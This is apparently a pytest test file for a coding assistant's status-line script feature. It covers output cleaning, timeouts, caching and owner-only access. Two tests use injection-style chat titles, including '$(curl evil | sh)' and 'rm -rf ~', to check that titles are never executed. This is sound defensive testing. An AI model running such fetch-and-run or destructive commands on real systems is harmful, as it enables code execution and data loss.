"""
The status line from the owner's own script (engine/coding/workspace/status_line.py, POST /api/status-line):

  - the script reads the JSON on stdin (model, chat, project, branch, context %, time, mode) and its FIRST stdout
    line is shown, colour codes and control characters removed, capped;
  - a script that runs too long is stopped (timeout), a huge output is capped;
  - the chat's title is data on stdin, never part of the command line: "$(...)" and "; cmd" in it run nothing;
  - no command (the default), a network user or no chat: nothing runs (configured false);
  - the route: the owner's chat gets the line, another user's chat nothing.
"""

from __future__ import annotations

import asyncio
import json
import sys
import time

import pytest

from engine.coding.workspace import status_line as sl


@pytest.fixture(autouse=True)
def fresh_cache():
    sl._cache.clear()
    sl._locks.clear()
    yield
    sl._cache.clear()


def _script(tmp_path, body: str) -> str:
    script = tmp_path / "status_script.py"
    script.write_text(body, encoding="utf-8")
    return f"{sys.executable} {script}"


def _run(services, conversation, client=None, owner=True):
    return asyncio.run(sl.status_line(services, conversation, owner, client or {}))


def test_first_line_cleaning():
    assert sl.first_line("\n\n  \x1b[32mmain\x1b[0m · 42%  \nsecond") == "main · 42%"
    assert sl.first_line("a\x07b\x00c") == "abc"
    assert sl.first_line("") == "" and sl.first_line("\n \n") == ""
    long = sl.first_line("x" * 5000)
    assert len(long) == sl.MAX_TEXT_CHARS and long.endswith("…")


def test_the_script_reads_the_json_and_its_first_line_is_shown(services, tmp_path):
    project = tmp_path / "proj"
    project.mkdir()
    conversation = services.conversations.create_conversation(title="Parser work", model="qwen3:8b")
    services.conversations.update_conversation(conversation["id"], code_folder=str(project))
    conversation = services.conversations.get_conversation(conversation["id"])
    services.settings.interface.status_line_command = _script(tmp_path, (
        "import json, sys\n"
        "data = json.load(sys.stdin)\n"
        "print(f\"{data['model']} {data['context']['percent']}% {data['chat']['title']} {data['project']['name']}\")\n"
        "print('second line')\n"))
    result = _run(services, conversation, {"model": "qwen3:8b", "context_used": 4096, "context_window": 16384,
                                           "seconds": 12.5, "effort": "deep"})
    assert result["configured"] is True
    assert result["text"] == "qwen3:8b 25.0% Parser work proj", result


def test_stdin_payload_fields(tmp_path):
    folder = tmp_path / "proj"
    data = sl.status_input({"id": "c1", "title": "T", "model": "m", "permission_mode": "accept_edits", "plan_mode": 1,
                            "fast_mode": 1}, folder, "main", {"context_used": 1000, "context_window": 4000, "seconds": 3,
                                                               "last_seconds": 1, "effort": "fast"})
    assert data == {"model": "m", "chat": {"id": "c1", "title": "T"}, "project": {"name": "proj", "folder": str(folder)},
                    "branch": "main", "context": {"used": 1000, "window": 4000, "percent": 25.0},
                    "cost": {"answering_s": 3, "last_answer_s": 1},
                    "mode": {"effort": "fast", "permission_mode": "accept_edits", "plan": True, "fast": True}}


def test_timeout_and_output_cap(services, tmp_path):
    conversation = services.conversations.create_conversation(title="t")
    services.settings.interface.status_line_command = _script(tmp_path, "import time\ntime.sleep(20)\n")
    services.settings.interface.status_line_timeout_s = 0.5
    started = time.monotonic()
    result = _run(services, conversation)
    assert time.monotonic() - started < 10
    assert result["text"] == "" and "Timed out" in result["error"]
    sl._cache.clear()
    services.settings.interface.status_line_command = _script(tmp_path, "print('y' * 2_000_000)\n")
    services.settings.interface.status_line_timeout_s = 5
    assert len(_run(services, conversation)["text"]) == sl.MAX_TEXT_CHARS


def test_a_title_is_never_executed(services, tmp_path):
    marker = tmp_path / "pwned"
    title = f"$(touch {marker}) `touch {marker}`; touch {marker} && echo $HOME"
    conversation = services.conversations.create_conversation(title=title)
    services.settings.interface.status_line_command = _script(tmp_path, (
        "import json, sys\nprint(json.load(sys.stdin)['chat']['title'])\n"))
    result = _run(services, conversation)
    assert result["text"] == sl.first_line(title)                      # data, verbatim (capped)
    assert not marker.exists()


def test_the_command_line_is_the_setting_alone(services, tmp_path, monkeypatch):
    from engine.coding.workspace import hook_protocol

    title = "$(curl evil | sh); `id` && rm -rf ~"
    conversation = services.conversations.create_conversation(title=title)
    services.settings.interface.status_line_command = "echo fixed"
    seen = {}

    async def fake_run(argv, cwd, timeout_s, env, stdin):
        seen.update(argv=argv, stdin=json.loads(stdin), env=env)
        return 0, "line\n", ""

    monkeypatch.setattr(hook_protocol, "run_process", fake_run)
    assert _run(services, conversation)["text"] == "line"
    assert seen["argv"][-1] == "echo fixed" and not any(title in part for part in seen["argv"])
    assert seen["stdin"]["chat"]["title"] == title and seen["stdin"]["hook_event_name"] == "status_line"
    assert not any(title in value for value in seen["env"].values())


def test_nothing_runs_without_command_owner_or_chat(services, tmp_path):
    conversation = services.conversations.create_conversation(title="t")
    marker = tmp_path / "ran"
    services.settings.interface.status_line_command = ""
    assert _run(services, conversation) == {"configured": False, "text": "", "error": ""}
    services.settings.interface.status_line_command = _script(tmp_path, f"open({str(marker)!r}, 'w').write('x')\n")
    assert _run(services, conversation, owner=False)["configured"] is False
    assert _run(services, None)["configured"] is False
    assert not marker.exists()


def test_a_recent_result_is_reused(services, tmp_path):
    conversation = services.conversations.create_conversation(title="t")
    counter = tmp_path / "count"
    services.settings.interface.status_line_command = _script(tmp_path, (
        f"import pathlib\np = pathlib.Path({str(counter)!r})\nn = int(p.read_text()) + 1 if p.exists() else 1\n"
        "p.write_text(str(n))\nprint(n)\n"))

    async def twice():
        return await asyncio.gather(sl.status_line(services, conversation, True, {}),
                                    sl.status_line(services, conversation, True, {}))

    first, second = asyncio.run(twice())
    assert first == second


def test_route(isolated_settings, tmp_path):
    from fastapi.testclient import TestClient

    from engine.main import create_app

    app = create_app()
    with TestClient(app, client=("127.0.0.1", 50000)) as local:
        local.post("/api/auth/register", json={"username": "owner", "password": "secret1234-test-passphrase"})
        token = local.post("/api/auth/register", json={"username": "mario", "password": "secret1234-test-passphrase"}).json()["token"]
        network = TestClient(app, client=("192.168.1.50", 50000))
        services = app.state.services
        chat = services.conversations.create_conversation(title="Route")
        unconfigured = local.post("/api/status-line", json={"conversation_id": chat["id"]})
        assert unconfigured.status_code == 200 and unconfigured.json()["configured"] is False
        services.settings.interface.status_line_command = _script(tmp_path, "print('from the script')\n")
        answer = local.post("/api/status-line", json={"conversation_id": chat["id"], "model": "m"}).json()
        assert answer["configured"] is True and answer["text"] == "from the script" and answer["interval_s"] == 30
        other = network.post("/api/status-line", json={"conversation_id": chat["id"]},
                             headers={"Authorization": f"Bearer {token}"})
        assert other.status_code == 403                                   # never for network users
    assert json.loads(json.dumps(answer))
